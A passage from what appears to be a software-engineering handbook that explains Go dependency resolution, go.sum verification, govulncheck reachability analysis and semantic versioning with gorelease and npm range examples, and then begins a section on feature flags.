<p><strong>1. A diamond, resolved by MVS.</strong> Five tiny local modules stand in for a proxy: <code>a</code> requires <code>c v1.2.0</code>, <code>b</code> requires <code>c v1.4.0</code> (which added <code>Parse</code>), and the app also uses the breaking <code>c/v2</code>. The <code>replace</code> lines map versions to local directories.</p>
<pre><code>// a/go.mod
module example.com/a

go 1.24

require example.com/c v1.2.0

// b/go.mod
module example.com/b

go 1.24

require example.com/c v1.4.0</code></pre>
<pre><code>module example.com/app

go 1.24

require (
	example.com/a v1.0.0
	example.com/b v1.0.0
	example.com/c/v2 v2.0.0
)

require example.com/c v1.4.0 // indirect

// Local stand-ins for a module proxy. Only the main module's replace
// directives count; replaces inside a and b would be ignored.
replace (
	example.com/a v1.0.0 =&gt; ../a
	example.com/b v1.0.0 =&gt; ../b
	example.com/c v1.2.0 =&gt; ../c12
	example.com/c v1.4.0 =&gt; ../c14
	example.com/c/v2 v2.0.0 =&gt; ../c2
)</code></pre>
<p><code>go mod tidy</code> wrote the <code>// indirect</code> line by itself: the app never imports <code>c</code> v1, but MVS needs to record the selected version. <code>c/v2</code> changed <code>Version</code> to <code>Version(verbose bool)</code>, a breaking change, so its <code>go.mod</code> says <code>module example.com/c/v2</code>:</p>
<pre><code>package main

import (
	"fmt"

	"example.com/a"
	"example.com/b"
	c2 "example.com/c/v2"
)

func main() {
	fmt.Println(a.Hello())
	fmt.Println(b.Hello())
	fmt.Println("app uses", c2.Version(true))
}</code></pre>
<pre><code>$ go run .
a uses c v1.4.0
b uses c v1.4.0, parsed x
app uses c v2.0.0

$ go mod graph                      # every edge: "who requires what"
example.com/app example.com/a@v1.0.0
example.com/app example.com/b@v1.0.0
example.com/app example.com/c@v1.4.0
example.com/app example.com/c/v2@v2.0.0
example.com/app go@1.24
example.com/a@v1.0.0 example.com/c@v1.2.0
example.com/a@v1.0.0 go@1.24
example.com/b@v1.0.0 example.com/c@v1.4.0
…

$ go list -m all                    # the build list MVS chose
example.com/app
example.com/a v1.0.0 =&gt; ../a
example.com/b v1.0.0 =&gt; ../b
example.com/c v1.4.0 =&gt; ../c14
example.com/c/v2 v2.0.0 =&gt; ../c2

$ go mod why -m example.com/c       # the shortest import path that needs it
# example.com/c
example.com/app
example.com/a
example.com/c</code></pre>
<p>Read the output: <code>a</code> asked for v1.2.0 but runs with v1.4.0, the single copy MVS selected. <code>go mod graph</code> still shows <code>a</code>'s original request, so you can see <em>why</em>. v1 and v2 live side by side under different import paths.</p>

<p><strong>2. go.sum is the pin.</strong> One real module, its two lines:</p>
<pre><code>golang.org/x/text v0.3.7 h1:olpwvP2KacW1ZWvsR7uQhoyTYvKAupfQrRGBFM352Gk=
golang.org/x/text v0.3.7/go.mod h1:u+2+/6zg+i71rQMx5EYifcz6MCKuco9NR6JIITiCfzQ=</code></pre>

<p><strong>3. Is a known vulnerability actually reachable?</strong> <code>golang.org/x/text</code> v0.3.7 has GO-2022-1059 (CVE-2022-32149): a crafted <code>Accept-Language</code> header makes <code>ParseAcceptLanguage</code> very slow, fixed in v0.3.8. Two programs in one module, same dependency:</p>
<pre><code>// Command calls parses an Accept-Language header with x/text v0.3.7.
package main

import (
	"fmt"
	"os"

	"golang.org/x/text/language"
)

func main() {
	// The header comes from the client: untrusted input.
	tags, _, err := language.ParseAcceptLanguage(os.Getenv("ACCEPT_LANGUAGE"))
	fmt.Println(tags, err)
}</code></pre>
<p>The second program (<code>./imports</code>) only uses <code>language.English</code> and <code>language.MustParse</code>. govulncheck builds a call graph from your code, not just the module list:</p>
<pre><code>$ go run golang.org/x/vuln/cmd/govulncheck@v1.10.0 ./calls
=== Symbol Results ===

Vulnerability #1: GO-2022-1059
    Denial of service via crafted Accept-Language header in
    golang.org/x/text/language
  More info: https://pkg.go.dev/vuln/GO-2022-1059
  Module: golang.org/x/text
    Found in: golang.org/x/text@v0.3.7
    Fixed in: golang.org/x/text@v0.3.8
    Example traces found:
      #1: calls/main.go:13:46: calls.main calls language.ParseAcceptLanguage

Your code is affected by 1 vulnerability from 1 module.
This scan also found 1 vulnerability in packages you import and 16
vulnerabilities in modules you require, but your code doesn't appear to call
these vulnerabilities.
exit status 3

$ go run golang.org/x/vuln/cmd/govulncheck@v1.10.0 ./imports
=== Symbol Results ===

No vulnerabilities found.

Your code is affected by 0 vulnerabilities.
This scan also found 2 vulnerabilities in packages you import and 16
vulnerabilities in modules you require, but your code doesn't appear to call
these vulnerabilities.</code></pre>
<p>Real run (laptop, Go 1.27.1, vuln DB of December 2026). The first program has a trace into the vulnerable function and exits with status 3; the second imports the same package but never calls it, so it is reported only as informational. The "16 in modules you require" were mostly standard-library advisories for the laptop's Go 1.27.1 toolchain: the fix there is a Go patch release, not a <code>go get</code>. A tool that only reads <code>go.sum</code> would flag both programs equally.</p>

<p><strong>Updating without big jumps.</strong> Dependabot (GitHub) and Renovate open a pull request per update and CI tests it. Group minor/patch updates weekly; review majors one by one.</p>
<p><strong>Real-world scenario (hypothetical).</strong> A payments service has 12 direct and 140 transitive modules and has not updated in two years. A reachable CVE lands in its HTTP router. The fix exists only in the router's v3; v1 is unmaintained. The "one-line" fix becomes a 40-file migration, done in an emergency. The neighbouring team, merging Renovate PRs every week, ships the same fix in one small PR that afternoon.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>Floating versions and no lockfile.</strong> <code>"^1.2.0"</code> without a committed <code>package-lock.json</code>, or <code>pip install requests</code> without pins, means CI and production can resolve different code. Commit the lock (or <code>go.sum</code>) and build with <code>npm ci</code>-style "install exactly the lock" commands.</li>
  <li><strong>Never updating, then one huge jump.</strong> Updates are cheapest when small and frequent. Two years of drift turns a security patch into a migration done under pressure.</li>
  <li><strong><code>replace</code> left in a library.</strong> It only works in the main module, so <em>your</em> tests pass with the fork while every consumer silently gets the original. Same for <code>exclude</code>. Upstream the fix, or publish a real version.</li>
  <li><strong>Abandoned or one-person dependencies.</strong> Check who maintains it, how often it releases, and how many transitive deps it drags in. For a trivial helper, copy twenty lines instead of adding a module.</li>
  <li><strong>Trusting install scripts.</strong> npm <code>postinstall</code> and Python <code>setup.py</code> run arbitrary code on the developer laptop and CI runner at install time, with their credentials in reach. Go does not run code at download time; <code>go generate</code> runs only when you call it. In npm, consider <code>--ignore-scripts</code> in CI.</li>
  <li><strong>Turning off verification to "fix" an error.</strong> <code>GOSUMDB=off</code>, <code>GONOSUMDB=*</code> or deleting the <code>go.sum</code> line silence exactly the alarm that catches tampered modules. A <code>go.sum</code> mismatch is a security event until proven otherwise.</li>
  <li><strong>Alert fatigue from "found in your modules".</strong> Scanners that ignore reachability flag everything; teams learn to ignore them. Prefer reachability (govulncheck) and fix the called ones first.</li>
</ul>
<div class="callout warn"><strong>A mismatched hash is not a cache problem.</strong> <code>verifying module: checksum mismatch</code> means the bytes you got differ from the bytes recorded before. Do not delete <code>go.sum</code> lines to make it go away; find out which side changed.</div>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>Your real dependency count is the transitive one: <code>go list -m all</code>, <code>go mod graph</code>, <code>go mod why</code>.</li>
  <li>Go's MVS picks the highest <em>required</em> version, deterministically; a new major is a new import path, so v1 and v2 can coexist.</li>
  <li><code>go.sum</code> + the proxy + <code>sum.golang.org</code> stop vanished or altered bytes, not malicious releases. Review who you depend on.</li>
  <li>Update small and often (Dependabot / Renovate), and use reachability (govulncheck) to decide what is urgent.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#semantic-versioning">Semantic Versioning</a> · <a href="#build-caching">Build Caching</a> · <a href="#ci-cd">CI/CD</a> · <a href="#docker">Docker</a> · <a href="#api-versioning">API Versioning</a> · <a href="#secrets-management">Secrets Management</a></p>
`;
CONTENT["semantic-versioning"] = `
<p class="tldr"><strong>TL;DR</strong>: A version number is a promise to the people who depend on you. In <code>MAJOR.MINOR.PATCH</code>, PATCH means "bug fix, nothing to change", MINOR means "new things, nothing breaks", MAJOR means "you may have to edit your code". Like a building's floor plan revision: repainting is a patch, a new room is minor, moving the walls is major. Go adds one strict rule: a new major version gets a new import path (<code>/v2</code>).</p>

<h2>The problem it solves</h2>
<p>Your module has hundreds of users you will never meet. When you publish a new version, each of them (and every tool like Dependabot) needs to know one thing: <em>can I take this without reading the diff?</em> A bare number like "build 4127" or a date doesn't say. Semantic Versioning 2.0.0 (semver.org) (semver) encodes compatibility in the number, so humans and resolvers can decide automatically which upgrades are safe. Without it, every dependency update is a manual investigation, and <a href="#dependency-hell">dependency hell</a> gets much worse.</p>

<h2>How it works</h2>
<p>Semver applies to a <strong>declared public API</strong>: the exported functions and types, a CLI's flags, an HTTP API's fields. Once a version is released, its contents must never change; any fix is a new version.</p>
<figure class="diagram">
<svg viewBox="0 0 780 320" role="img" aria-label="Anatomy of v1.4.2-rc.1+build.7: MAJOR 1 for breaking changes, MINOR 4 for compatible additions, PATCH 2 for fixes, pre-release rc.1 sorts before 1.4.2, build metadata is ignored for ordering. Below, a decision flow: did anything break, then MAJOR; did you add public API, then MINOR; otherwise PATCH.">
  <defs><marker id="arr-semv-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <text x="38" y="58" text-anchor="middle" class="title">v</text>
  <rect class="box bad" x="55" y="30" width="125" height="44" rx="8"/><text x="117" y="58" text-anchor="middle" class="title">1</text>
  <text x="190" y="58" text-anchor="middle" class="title">.</text>
  <rect class="box accent" x="200" y="30" width="125" height="44" rx="8"/><text x="262" y="58" text-anchor="middle" class="title">4</text>
  <text x="335" y="58" text-anchor="middle" class="title">.</text>
  <rect class="box ok" x="345" y="30" width="125" height="44" rx="8"/><text x="407" y="58" text-anchor="middle" class="title">2</text>
  <rect class="box" x="482" y="30" width="135" height="44" rx="8"/><text x="549" y="58" text-anchor="middle" class="title">-rc.1</text>
  <rect class="box muted" x="629" y="30" width="135" height="44" rx="8"/><text x="696" y="58" text-anchor="middle" class="title">+build.7</text>
  <text x="117" y="98" text-anchor="middle" class="title">MAJOR</text>
  <text x="117" y="116" text-anchor="middle" class="small">breaking change</text>
  <text x="117" y="131" text-anchor="middle" class="small">callers may edit code</text>
  <text x="262" y="98" text-anchor="middle" class="title">MINOR</text>
  <text x="262" y="116" text-anchor="middle" class="small">new API, compatible</text>
  <text x="262" y="131" text-anchor="middle" class="small">resets PATCH to 0</text>
  <text x="407" y="98" text-anchor="middle" class="title">PATCH</text>
  <text x="407" y="116" text-anchor="middle" class="small">compatible bug fix</text>
  <text x="407" y="131" text-anchor="middle" class="small">no API change</text>
  <text x="549" y="98" text-anchor="middle" class="title">pre-release</text>
  <text x="549" y="116" text-anchor="middle" class="small">sorts before 1.4.2</text>
  <text x="549" y="131" text-anchor="middle" class="small">no stability promise</text>
  <text x="696" y="98" text-anchor="middle" class="title">build metadata</text>
  <text x="696" y="116" text-anchor="middle" class="small">ignored for ordering</text>
  <text x="696" y="131" text-anchor="middle" class="small">(Go doesn't use it)</text>

  <path class="line dashed" d="M20 152 H760"/>
  <rect class="box" x="20" y="172" width="250" height="52" rx="8"/>
  <text x="145" y="194" text-anchor="middle">Can any existing caller</text>
  <text x="145" y="212" text-anchor="middle">break (compile or behaviour)?</text>
  <path class="line" d="M270 198 H318" marker-end="url(#arr-semv-1)"/>
  <text x="294" y="190" text-anchor="middle" class="small">no</text>
  <rect class="box" x="320" y="172" width="220" height="52" rx="8"/>
  <text x="430" y="194" text-anchor="middle">Did you add exported</text>
  <text x="430" y="212" text-anchor="middle">API or new behaviour?</text>
  <path class="line" d="M540 198 H588" marker-end="url(#arr-semv-1)"/>
  <text x="564" y="190" text-anchor="middle" class="small">no</text>
  <rect class="box ok" x="590" y="176" width="170" height="44" rx="8"/>
  <text x="675" y="196" text-anchor="middle" class="title">PATCH</text>
  <text x="675" y="212" text-anchor="middle" class="small">v1.4.2 → v1.4.3</text>
  <path class="line" d="M145 224 V258" marker-end="url(#arr-semv-1)"/>
  <text x="155" y="246" class="small">yes</text>
  <rect class="box bad" x="45" y="260" width="200" height="48" rx="8"/>
  <text x="145" y="280" text-anchor="middle" class="title">MAJOR</text>
  <text x="145" y="297" text-anchor="middle" class="small">v1.4.2 → v2.0.0 (Go: /v2 path)</text>
  <path class="line" d="M430 224 V258" marker-end="url(#arr-semv-1)"/>
  <text x="440" y="246" class="small">yes</text>
  <rect class="box accent" x="330" y="260" width="200" height="48" rx="8"/>
  <text x="430" y="280" text-anchor="middle" class="title">MINOR</text>
  <text x="430" y="297" text-anchor="middle" class="small">v1.4.2 → v1.5.0</text>
</svg>
<figcaption>Ask the questions in this order. "Could break someone" beats "it's a tiny change".</figcaption>
</figure>

<p><strong>The rules that trip people up</strong> (semver.org 2.0.0):</p>
<ul>
  <li><strong>0.y.z</strong> is initial development: "Anything MAY change at any time." 1.0.0 is the moment you promise a stable API. Go's docs say the same about v0.</li>
  <li><strong>Pre-release</strong> (<code>-alpha</code>, <code>-rc.1</code>): lower precedence than the release, and no compatibility promise.</li>
  <li><strong>Build metadata</strong> (<code>+build.7</code>) "MUST be ignored when determining version precedence", so <code>1.0.0+a</code> and <code>1.0.0+b</code> are equal. Go's module tooling doesn't support it (its one exception is <code>+incompatible</code>).</li>
  <li><strong>Never modify a release.</strong> Shipped a breaking change in a minor by mistake? The semver FAQ: fix it and release a new minor that restores compatibility; "it is unacceptable to modify versioned releases".</li>
</ul>

<h3>Precedence: how versions sort</h3>
<figure class="diagram">
<svg viewBox="0 44 780 196" role="img" aria-label="Versions in precedence order from v0.9.12 through the pre-releases of v1.0.0 (alpha, alpha.1, alpha.beta, beta.2, beta.11, rc.1), then v1.0.0 equal to v1.0.0+build.7, then v1.2.0 and v1.10.0.">
  <path class="line dashed accent" d="M126 72 H506"/>
  <text x="316" y="62" text-anchor="middle" class="small">pre-releases of 1.0.0: all lower than 1.0.0</text>
  <path class="line" d="M30 120 H760"/>
  <circle class="box" cx="50" cy="120" r="5"/><circle class="box accent" cx="126" cy="120" r="5"/><circle class="box accent" cx="202" cy="120" r="5"/><circle class="box accent" cx="278" cy="120" r="5"/><circle class="box accent" cx="354" cy="120" r="5"/><circle class="box accent" cx="430" cy="120" r="5"/><circle class="box accent" cx="506" cy="120" r="5"/><circle class="box ok" cx="582" cy="120" r="6"/><circle class="box" cx="658" cy="120" r="5"/><circle class="box" cx="734" cy="120" r="5"/>
  <text x="50" y="102" text-anchor="middle" class="small">v0.9.12</text>
  <text x="126" y="146" text-anchor="middle" class="small">1.0.0-alpha</text>
  <text x="202" y="102" text-anchor="middle" class="small">-alpha.1</text>
  <text x="278" y="146" text-anchor="middle" class="small">-alpha.beta</text>
  <text x="354" y="102" text-anchor="middle" class="small">-beta.2</text>
  <text x="430" y="146" text-anchor="middle" class="small">-beta.11</text>
  <text x="506" y="102" text-anchor="middle" class="small">-rc.1</text>
  <text x="582" y="146" text-anchor="middle" class="small">v1.0.0</text>
  <text x="582" y="161" text-anchor="middle" class="small">= v1.0.0+build.7</text>
  <text x="658" y="102" text-anchor="middle" class="small">v1.2.0</text>
  <text x="734" y="146" text-anchor="middle" class="small">v1.10.0</text>
  <text x="18" y="124" text-anchor="middle" class="small">low</text>
  <text x="770" y="108" text-anchor="end" class="small">high</text>
  <rect class="box muted" x="20" y="182" width="235" height="44" rx="6"/>
  <text x="137" y="200" text-anchor="middle" class="small">numbers compare as numbers:</text>
  <text x="137" y="215" text-anchor="middle" class="small">1.10.0 &gt; 1.2.0, beta.11 &gt; beta.2</text>
  <rect class="box muted" x="272" y="182" width="235" height="44" rx="6"/>
  <text x="389" y="200" text-anchor="middle" class="small">text compares in ASCII order;</text>
  <text x="389" y="215" text-anchor="middle" class="small">more fields win: alpha &lt; alpha.1</text>
  <rect class="box muted" x="524" y="182" width="236" height="44" rx="6"/>
  <text x="642" y="200" text-anchor="middle" class="small">numeric ids sort before text ids;</text>
  <text x="642" y="215" text-anchor="middle" class="small">build metadata never counts</text>
</svg>
<figcaption>Exactly the order <code>semver.Sort</code> printed in the example below. A string sort would put v1.10.0 before v1.2.0.</figcaption>
</figure>

<h3>Ranges: npm floats, Go doesn't</h3>
<p>npm dependencies are usually <em>ranges</em>. <code>^</code> allows anything that doesn't change the left-most non-zero part; <code>~</code> allows patches only. Below 1.0, <code>^0.2.3</code> is as tight as a tilde, because 0.x minors may break. Go has <strong>no ranges</strong>: a <code>require</code> is a minimum, and <a href="#dependency-hell">minimal version selection</a> takes the highest minimum anyone asked for, never a newer one just because it was published.</p>
<pre><code>// npm's own semver package, the one npm uses to resolve ranges.
const semver = require(process.env.NPM_SEMVER);
const candidates = ["1.2.3", "1.2.9", "1.3.0", "1.9.0", "2.0.0", "2.0.0-rc.1", "0.2.5", "0.3.0"];
for (const r of ["^1.2.3", "~1.2.3", "^0.2.3", "1.x"]) {
  const ok = candidates.filter((v) =&gt; semver.satisfies(v, r));
  console.log(r.padEnd(7), "-&gt;", semver.validRange(r).padEnd(22), ok.join(" "));
}</code></pre>
<pre><code>$ node ranges.js        # npm's bundled semver 7.7.4
^1.2.3  -&gt; &gt;=1.2.3 &lt;2.0.0-0       1.2.3 1.2.9 1.3.0 1.9.0
~1.2.3  -&gt; &gt;=1.2.3 &lt;1.3.0-0       1.2.3 1.2.9
^0.2.3  -&gt; &gt;=0.2.3 &lt;0.3.0-0       0.2.5
1.x     -&gt; &gt;=1.0.0 &lt;2.0.0-0       1.2.3 1.2.9 1.3.0 1.9.0</code></pre>
<p>Note <code>&lt;2.0.0-0</code>: it also keeps out <code>2.0.0-rc.1</code>. npm skips pre-releases of other versions unless you ask for them.</p>

<h3>Go module versions</h3>
<ul>
  <li><strong>Tags are versions.</strong> A git tag <code>v1.4.2</code> on the module's repo is the release; the leading <code>v</code> is required.</li>
  <li><strong>v2+ changes the module path.</strong> <code>module example.com/store/v2</code>, imported as <code>example.com/store/v2</code>. Different path = different module, so v1 and v2 can be in one build.</li>
  <li><strong><code>+incompatible</code></strong> marks a v2+ tag from a repo with no <code>go.mod</code> (made before modules) and no <code>/vN</code> path, so Go can't apply the import-path rule.</li>
  <li><strong>Pseudo-versions</strong> name an untagged commit: <code>vX.0.0-yyyymmddhhmmss-abcdef123456</code> (UTC commit time, 12-char hash). After tag v1.2.3 the next commit is <code>v1.2.4-0.2026…-hash</code>, which sorts before the real v1.2.4. Let the go command generate them.</li>
</ul>
<pre><code>$ go list -m golang.org/x/exp@latest        # no tags: a pseudo-version
golang.org/x/exp v0.0.0-20261201173642-769317750722

$ go list -m github.com/docker/docker@latest   # v2+ tags, no /vN path
github.com/docker/docker v28.5.2+incompatible</code></pre>

<h3>What counts as a breaking change in Go</h3>
<table>
  <tr><th>Change to exported API</th><th>Breaks callers?</th><th>Bump (v1+)</th></tr>
  <tr><td>Fix a bug, same API, documented behaviour kept</td><td>No</td><td>PATCH</td></tr>
  <tr><td>Add a function, type, constant, or a method to a <em>struct</em> type</td><td>No</td><td>MINOR</td></tr>
  <tr><td>Add a field to a struct</td><td>Usually no; breaks unkeyed literals <code>T{1, 2}</code> and <code>==</code> if the new field isn't comparable</td><td>MINOR (keyed literals are on the caller)</td></tr>
  <tr><td>Remove or rename an exported identifier</td><td>Yes: compile error</td><td>MAJOR</td></tr>
  <tr><td>Change a signature (add a parameter, add a result, change a type)</td><td>Yes, even adding a variadic parameter breaks code using the function as a value</td><td>MAJOR</td></tr>
  <tr><td><strong>Add a method to an interface</strong></td><td>Yes: every implementation outside your package stops satisfying it</td><td>MAJOR</td></tr>
  <tr><td>Change behaviour callers rely on (error values, defaults, ordering)</td><td>Yes, at runtime; no tool can see it</td><td>MAJOR</td></tr>
</table>
<p>Ways to avoid a major: add <code>NewThingWithOptions</code> instead of changing <code>NewThing</code>; add a new interface (<code>Deleter</code>) and check for it with a type assertion instead of growing <code>Store</code>; deprecate with a <code>// Deprecated:</code> comment and remove only in the next major.</p>

<h3>Versioning schemes compared</h3>
<table>
  <tr><th>Scheme</th><th>Looks like</th><th>Number tells you</th><th>Good fit</th><th>Watch out</th></tr>
  <tr><td><strong>SemVer</strong></td><td><code>v2.3.1</code></td><td>compatibility: what upgrading costs</td><td>libraries, APIs, anything others depend on</td><td>only as honest as its maintainers; needs a defined public API</td></tr>
  <tr><td><strong>CalVer</strong></td><td><code>24.04</code> (Ubuntu <code>YY.0M</code>), pip <code>YY.MINOR</code></td><td>when it was released, support windows</td><td>apps, OSes, tools on a release train</td><td>says nothing about breaking changes; resolvers can't reason about it</td></tr>
  <tr><td><strong>"ZeroVer"</strong> (stuck on 0.x)</td><td><code>0.47.2</code></td><td>"anything may change", forever</td><td>a genuinely young project</td><td>users pin exactly and stop upgrading; npm's <code>^</code> treats 0.x minors as breaking</td></tr>
  <tr><td><strong>Build number / git SHA</strong></td><td><code>4127</code>, <code>a1b2c3d</code></td><td>which build, exactly</td><td>internal services deployed by digest</td><td>fine for artifacts, useless as an API contract</td></tr>
</table>

<h3>Automating the bump</h3>
<p><strong>Conventional Commits</strong> encode the bump in the commit message: <code>fix:</code> → PATCH, <code>feat:</code> → MINOR, <code>feat!:</code> or a <code>BREAKING CHANGE:</code> footer → MAJOR. <strong>release-please</strong> (Google) reads them and keeps a release PR with the next version and changelog; <strong>semantic-release</strong> does it fully in CI on merge. Both trust the commit messages, so pair them with an API checker: Go's <code>apidiff</code> and <code>gorelease</code> (in <code>golang.org/x/exp</code>) compare the exported API of two versions.</p>

<h2>Example</h2>
<p><strong>1. Precedence with <code>golang.org/x/mod/semver</code></strong>, the package the go command itself uses. An <code>Example</code> test with pinned output:</p>
<pre><code>package order

import (
	"fmt"

	"golang.org/x/mod/semver"
)

func Example() {
	// Go's semver package wants the leading "v", like Go module versions.
	vs := []string{
		"v1.0.0", "v1.0.0-rc.1", "v1.0.0-beta.11", "v1.0.0-beta.2",
		"v1.0.0-alpha", "v1.0.0-alpha.1", "v1.0.0-alpha.beta",
		"v0.9.12", "v1.10.0", "v1.2.0", "v1.0.0+build.7",
	}
	semver.Sort(vs)
	fmt.Println(vs)

	// Numbers compare as numbers, not text: 10 &gt; 2.
	fmt.Println(semver.Compare("v1.10.0", "v1.2.0"))
	// A pre-release sorts before its release.
	fmt.Println(semver.Compare("v1.0.0-rc.1", "v1.0.0"))
	// Build metadata is ignored for precedence.
	fmt.Println(semver.Compare("v1.0.0+build.7", "v1.0.0+build.8"))

	fmt.Println(semver.Prerelease("v2.1.0-rc.1+linux"), semver.Build("v2.1.0-rc.1+linux"))
	fmt.Println(semver.Major("v2.1.0"), semver.MajorMinor("v2.1.0"), semver.Canonical("v2.1"))
	fmt.Println(semver.IsValid("v1.2.3"), semver.IsValid("1.2.3"), semver.IsValid("v1.02.3"))
}</code></pre>
<pre><code>[v0.9.12 v1.0.0-alpha v1.0.0-alpha.1 v1.0.0-alpha.beta v1.0.0-beta.2 v1.0.0-beta.11 v1.0.0-rc.1 v1.0.0 v1.0.0+build.7 v1.2.0 v1.10.0]
1
-1
0
-rc.1 +linux
v2 v2.1 v2.1.0
true false false</code></pre>
<p><code>IsValid("1.2.3")</code> is false: Go versions need the <code>v</code>. <code>v1.02.3</code> is invalid: semver forbids leading zeros. <code>Canonical("v2.1")</code> fills in the missing patch.</p>

<p><strong>2. Let a tool pick the bump.</strong> A tiny module, tagged <code>v1.0.0</code>:</p>
<pre><code>// Package store is a tiny key-value API, released as v1.0.0.
package store

import "errors"

var ErrNotFound = errors.New("store: not found")

// Store is implemented by callers too (mocks, other backends).
type Store interface {
	Get(key string) (string, error)
}

type Mem struct{ m map[string]string }

func New() *Mem { return &amp;Mem{m: map[string]string{}} }

func (s *Mem) Get(key string) (string, error) {
	v, ok := s.m[key]
	if !ok {
		return "", ErrNotFound
	}
	return v, nil
}

func (s *Mem) Put(key, value string) { s.m[key] = value }</code></pre>
<p>First commit adds <code>(*Mem).Len</code>. Then a "small cleanup": rename the error, make <code>Put</code> return an error, add <code>Delete</code> to the interface:</p>
<pre><code>// Package store is a tiny key-value API; this revision breaks callers.
package store

import "errors"

// Renamed from ErrNotFound.
var ErrMissing = errors.New("store: missing")

type Store interface {
	Get(key string) (string, error)
	Delete(key string) error // new method: every outside implementation breaks
}

type Mem struct{ m map[string]string }

func New() *Mem { return &amp;Mem{m: map[string]string{}} }

func (s *Mem) Get(key string) (string, error) {
	v, ok := s.m[key]
	if !ok {
		return "", ErrMissing
	}
	return v, nil
}

// Put now returns an error: callers using it as a func(string, string) break.
func (s *Mem) Put(key, value string) error { s.m[key] = value; return nil }

func (s *Mem) Delete(key string) error { delete(s.m, key); return nil }

func (s *Mem) Len() int { return len(s.m) }</code></pre>
<p><code>gorelease</code> (x/exp, pinned pseudo-version) compares the working tree against the base version, fetched through a local <code>file://</code> <code>GOPROXY</code> for this demo:</p>
<pre><code>$ gorelease -base=v1.0.0
# example.com/store
## compatible changes
(*Mem).Len: added

# summary
Suggested version: v1.1.0</code></pre>
<pre><code>$ gorelease -base=v1.0.0
# example.com/store
## incompatible changes
(*Mem).Put: changed from func(string, string) to func(string, string) error
ErrNotFound: removed
Store.Delete: added
## compatible changes
(*Mem).Delete: added
(*Mem).Len: added
ErrMissing: added

# summary
Cannot suggest a release version.
Incompatible changes were detected.
# exit code 1

$ gorelease -base=v1.0.0 -version=v1.2.0
…
v1.2.0 is not a valid semantic version for this release.
There are incompatible changes.

# after changing go.mod to "module example.com/store/v2":
$ gorelease -base=example.com/store@v1.0.0 -version=v2.0.0
…
v2.0.0 is a valid semantic version for this release.</code></pre>
<p>Real output. All three incompatible changes compile fine <em>inside</em> the module; only callers break. A user with their own <code>Store</code> implementation (say a Redis one, or a test fake) fails with "missing method Delete". The tool refuses v1.2.0 and accepts v2.0.0 only after the module path gets <code>/v2</code>.</p>
<p><strong>Real-world scenario (hypothetical).</strong> A logging library with 3,000 importers adds one method to its exported <code>Sink</code> interface in v1.8.0, calling it "minor, just a new feature". Every importer with a custom sink (about one in ten) fails to build on their next <code>go get -u</code>, and Dependabot PRs go red across many repos. The fix that keeps v1: a separate <code>FlushSink</code> interface detected with a type assertion, in v1.8.1, with v1.8.0 retracted in <code>go.mod</code>.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>Breaking changes in a minor release.</strong> The most common semver failure, often an interface method or a changed default. Run gorelease/apidiff in CI on the exported API; behaviour changes still need a human.</li>
  <li><strong>Never reaching 1.0.</strong> Staying on 0.x to keep the freedom to break things pushes the cost onto users: they pin exactly and stop taking fixes. Go to 1.0 once people use it in production.</li>
  <li><strong>Versioning the binary instead of the API.</strong> A service's container tag and its HTTP API version are different things. Deploy services by build/SHA/digest; version the <em>contract</em> (<a href="#api-versioning">API versioning</a>) and libraries with semver.</li>
  <li><strong>Re-tagging a published version.</strong> proxy.golang.org caches modules and does not accept removal requests, and sum.golang.org keeps the original hash. Moving tag v1.4.2 to another commit gives users a checksum mismatch instead of your fix. Publish v1.4.3; use <code>retract</code> to warn people off the bad one.</li>
  <li><strong>Forgetting the <code>/v2</code> path.</strong> Tagging <code>v2.0.0</code> while <code>go.mod</code> still says <code>module example.com/store</code> doesn't make a usable v2 module. Change the module path and every internal import in the same commit.</li>
  <li><strong>Trusting commit messages blindly.</strong> release-please and semantic-release bump what the messages say. One <code>fix:</code> that renames a function ships a breaking patch release.</li>
</ul>
<div class="callout warn"><strong>Adding a method to an exported interface is a major change in Go.</strong> It looks like an addition, but every type outside your package that implemented the interface stops compiling.</div>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>MAJOR = callers may break, MINOR = compatible additions, PATCH = compatible fixes; 0.y.z promises nothing.</li>
  <li>Pre-releases sort before their release; numbers compare numerically; build metadata is ignored.</li>
  <li>In Go, a major bump is a new module path (<code>/v2</code>), and there are no ranges: MVS picks minimums.</li>
  <li>Let tools check the API (gorelease, apidiff); never change or re-tag a published version.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#dependency-hell">Dependency Hell</a> · <a href="#api-versioning">API Versioning</a> · <a href="#schema-versioning">Schema Versioning</a> · <a href="#ci-cd">CI/CD</a> · <a href="#rollbacks">Rollbacks</a></p>
`;
CONTENT["feature-flags"] = `
<p class="tldr"><strong>TL;DR</strong>: A feature flag is an <code>if</code> in your code whose condition lives outside the code, in a flag service or config, so you can turn a feature on or off without a new deploy. It splits <strong>deploy</strong> (the code is in production) from <strong>release</strong> (users see it). Think of a light switch wired in during construction: the wiring goes in early, and someone flips the switch when the room is ready.</p>

<h2>The problem it solves</h2>
<p>Without flags, the only way to show a feature to users is to deploy it, and the only way to hide it again is to deploy again. That couples two decisions that have different owners and different risks:</p>
<ul>
  <li><strong>Engineers want to merge small changes often.</strong> With trunk-based development (see <a href="#ci-cd">CI/CD</a>), unfinished work lands on <code>main</code> daily and needs a way to stay hidden.</li>
  <li><strong>The business wants to choose when users see it</strong>: after a launch email, for one customer first, for 1% of traffic while someone watches the graphs.</li>
  <li><strong>On-call wants an off switch.</strong> If the new checkout breaks at 3 a.m., turning it off in seconds beats waiting 15 minutes for a pipeline to build and roll out the previous version (see <a href="#rollbacks">Rollbacks</a>).</li>
</ul>
<p>A flag turns "release" into a runtime decision: per user, per percentage, per region, reversible in seconds, and with no deploy at all.</p>

<h2>How it works</h2>
<p>Your code asks a question with three parts: <strong>which flag</strong>, <strong>who is asking</strong> (the <em>evaluation context</em>: a user id plus attributes like plan, country, group), and <strong>the default</strong> to use if no answer can be found. The flag's definition (on/off, targeting rules, rollout percentage) lives in the flag service. The SDK evaluates it in a fixed order:</p>

<figure class="diagram">
